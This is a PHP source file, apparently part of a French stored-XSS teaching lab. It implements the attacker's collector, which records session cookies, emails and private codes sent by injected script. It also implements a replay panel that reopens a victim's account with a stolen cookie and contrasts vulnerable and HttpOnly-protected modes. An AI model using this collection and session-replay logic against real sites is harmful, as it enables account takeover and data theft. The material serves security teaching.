<?php
declare(strict_types=1);

if ($path === '/collecte') {
    if ($_SERVER['REQUEST_METHOD'] !== 'POST') stop_request(405, 'La collecte attend un POST du navigateur.');
    $origin = $_SERVER['HTTP_ORIGIN'] ?? '';
    if ($origin !== app_origin() && !(!hosted_mode() && $origin === 'null')) {
        stop_request(403, 'Seul le site du TP peut envoyer une capture.');
    }
    $mode = post_value('mode');
    $sid = post_value('session');
    if (!isset(MODES[$mode]) || ($sid !== '' && !preg_match('/\A[A-Za-z0-9,-]{16,128}\z/', $sid))) {
        stop_request(422, 'Capture invalide.');
    }
    // Le collecteur ne lit pas les fichiers de session; il enregistre uniquement ce que le JS envoie.
    $query = database('collector')->prepare('INSERT INTO captures (mode, session, email, private_code, created_at) VALUES (?, ?, ?, ?, ?)');
    $query->execute([$mode, $sid, mb_substr(post_value('email'), 0, 150), mb_substr(post_value('code'), 0, 150), gmdate('c')]);
    http_response_code(204);
    exit;
}

if (!in_array($path, ['/', '/panel', '/rejouer', '/journal'], true)) stop_request(404, 'Page inconnue.');
security_headers();
start_session('panel');
$mode = is_string($_GET['mode'] ?? null) && isset(MODES[$_GET['mode']]) ? $_GET['mode'] : 'vulnerable';
$db = database('collector');

if ($path === '/journal') {
    if ($_SERVER['REQUEST_METHOD'] !== 'GET') stop_request(405, 'GET uniquement.');
    header('Content-Type: application/json; charset=UTF-8');
    $query = $db->prepare('SELECT COALESCE(MAX(id), 0) FROM captures WHERE mode = ?');
    $query->execute([$mode]);
    echo json_encode(['last_id' => (int)$query->fetchColumn()]);
    exit;
}

function request_account(string $mode, ?string $sid = null): array
{
    // URL fixe vers NOTRE application. Le client HTTP n'a pas de cookie du navigateur de la victime.
    $request = curl_init(app_route('/' . $mode . '/api/compte'));
    curl_setopt_array($request, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => false,
        CURLOPT_CONNECTTIMEOUT => 2,
        CURLOPT_TIMEOUT => 4,
        CURLOPT_PROXY => '',
        CURLOPT_HTTPHEADER => $sid === null ? [] : ['Cookie: ' . MODES[$mode]['cookie'] . '=' . $sid],
    ]);
    $body = curl_exec($request);
    $status = (int)curl_getinfo($request, CURLINFO_RESPONSE_CODE);
    $error = curl_error($request);
    return ['status' => $status, 'data' => $body === false ? ['error' => $error] : json_decode($body, true)];
}

$replay = null;
$error = '';
if ($path === '/rejouer') {
    if ($_SERVER['REQUEST_METHOD'] !== 'POST') stop_request(405, 'Utilisez le bouton du panneau.');
    require_csrf();
    $query = $db->prepare('SELECT * FROM captures WHERE id = ?');
    $query->execute([post_value('capture_id')]);
    $capture = $query->fetch();
    if (!$capture || $capture['session'] === '') {
        $error = 'Aucun identifiant de session à réutiliser dans cette capture.';
        http_response_code(422);
    } else {
        $mode = $capture['mode'];
        // Preuve comparative : la même route privée, d'abord sans cookie, puis avec la capture.
        $replay = ['without' => request_account($mode), 'with' => request_account($mode, $capture['session'])];
    }
} elseif ($_SERVER['REQUEST_METHOD'] !== 'GET') {
    stop_request(405, 'GET uniquement.');
}

$query = $db->prepare('SELECT * FROM captures WHERE mode = ? ORDER BY id DESC LIMIT 1');
$query->execute([$mode]);
$captures = $query->fetchAll();
$lastId = $captures ? (int)$captures[0]['id'] : 0;
page_start('Panneau de test', 'attaquant', $mode);
mode_tabs($mode, '', true);
?>
<div class="page-heading"><p class="eyebrow">PANNEAU DE TEST · <?= e(MODES[$mode]['label']) ?></p><h1>Test XSS stockée</h1></div>
<?php if ($error): ?><p class="alert error" role="alert"><?= e($error) ?></p><?php endif; ?>
<?php if ($replay):
    $success = $replay['with']['status'] === 200;
    $account = is_array($replay['with']['data']) && ($replay['with']['data']['authenticated'] ?? false)
        ? $replay['with']['data'] : null;
?>
<section class="replay-result <?= $success ? 'success' : 'error' ?>" id="preuve" aria-live="polite">
    <p class="eyebrow">RÉSULTAT</p>
    <h2><?= $success ? 'Accès au compte autorisé' : 'Session refusée' ?></h2>
    <div class="proof-grid"><div><span>Sans cookie</span><strong data-without-status>HTTP <?= (int)$replay['without']['status'] ?></strong></div><div><span>Avec le cookie</span><strong data-with-status>HTTP <?= (int)$replay['with']['status'] ?></strong></div></div>
    <?php if ($success && $account): ?>
    <div class="account-preview"><h3>Espace d’Alice</h3><dl><dt>Compte</dt><dd><?= e($account['name'] ?? '') ?></dd><dt>E-mail</dt><dd><?= e($account['email'] ?? '') ?></dd><dt>Code privé</dt><dd><code><?= e($account['private_code'] ?? '') ?></code></dd></dl></div>
    <?php endif; ?>
    <details><summary>Afficher la réponse technique</summary><pre><?= e(json_encode($replay['with']['data'], JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: 'Réponse indisponible.') ?></pre></details>
</section>
<?php endif; ?>
<div class="two-columns wide-left test-start">
    <section class="card"><h2>À faire</h2>
    <div class="actions"><a class="button" href="<?= e(app_route('/' . $mode . '/deposer', ['exemple' => '1'])) ?>">1. Publier le lien</a><a class="button secondary" href="<?= e(app_route('/' . $mode . '/connexion')) ?>">2. Ouvrir Alice</a></div>
        <p class="muted">Connecte Alice, puis clique sur le lien de son mur.</p>
        <details><summary>Options avancées</summary>
            <p><a class="text-link" href="<?= e(app_route('/' . $mode . '/deposer', ['exemple' => '1', 'type' => 'auto'])) ?>">Déclencher le script à l’affichage</a></p>
            <details><summary>Afficher le code du lien</summary><pre class="payload-code"><?= e(demo_payload($mode)) ?></pre></details>
        </details>
    </section>
    <aside class="card tinted"><h2>Parcours</h2><ol class="checklist compact-checklist"><li>Publie le lien.</li><li>Clique dessus chez Alice.</li><li>Reviens ici et teste la session.</li></ol></aside>
</div>
<section class="section" data-captures data-mode="<?= e($mode) ?>" data-last-id="<?= $lastId ?>" data-journal-url="<?= e(collector_route('/journal', ['mode' => $mode])) ?>">
    <div class="section-heading"><div><p class="eyebrow">ÉTAPE 4/4</p><h2>Résultat</h2></div><a class="button secondary" href="<?= e(collector_route('/', ['mode' => $mode])) ?>">Actualiser</a></div>
    <p class="capture-notice" data-capture-notice role="status" hidden>Une nouvelle capture est arrivée. <a href="<?= e(collector_route('/', ['mode' => $mode])) ?>">Afficher la capture</a></p>
    <?php if (!$captures): ?><div class="empty"><?= $mode === 'protegee' ? 'Aucune capture attendue pour cette version.' : 'En attente du clic d’Alice.' ?></div><?php endif; ?>
    <div class="captures">
    <?php foreach ($captures as $capture): ?>
        <article class="card capture"><div class="section-heading"><h3>Capture #<?= (int)$capture['id'] ?></h3><span class="pill"><?= $capture['session'] !== '' ? 'Cookie reçu' : 'Cookie masqué' ?></span></div>
            <dl class="capture-data"><dt>Compte</dt><dd><?= e($capture['email']) ?></dd><dt>Code</dt><dd><code><?= e($capture['private_code']) ?></code></dd></dl>
            <details><summary>Identifiant de session</summary><code class="sid"><?= e($capture['session'] ?: 'Inaccessible avec HttpOnly') ?></code></details>
            <?php if ($capture['session'] !== ''): ?><form method="post" action="<?= e(collector_route('/rejouer')) ?>"><?= csrf_field() ?><input type="hidden" name="capture_id" value="<?= (int)$capture['id'] ?>"><button type="submit">3. Ouvrir le compte avec ce cookie</button></form>
            <?php else: ?><p class="muted">Le script a tourné, mais HttpOnly cache le cookie.</p><?php endif; ?>
        </article>
    <?php endforeach; ?>
    </div>
</section>
<?php page_end(); ?>
